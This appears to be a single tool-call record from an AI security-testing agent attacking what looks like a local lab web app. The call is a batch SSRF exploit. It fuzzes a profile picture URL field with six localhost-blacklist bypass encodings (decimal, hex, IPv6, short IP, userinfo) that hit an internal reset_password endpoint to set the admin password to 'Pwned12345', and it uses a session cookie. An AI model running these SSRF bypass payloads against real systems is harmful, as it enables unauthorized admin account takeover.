# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试 localhost 黑名单绕过格式","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"email=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url={{params(url)}}","concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o"},"max-body-size":300,"max-requests":6,"method":"POST","url":"http://127.0.0.1:32822/profile","variables":{"url":["http://localhost:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://2130706433:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://[::1]:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://0x7f000001:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://127.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://example.com@127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345"]}},"identifier":"ssrf_bypass_batch"}
```

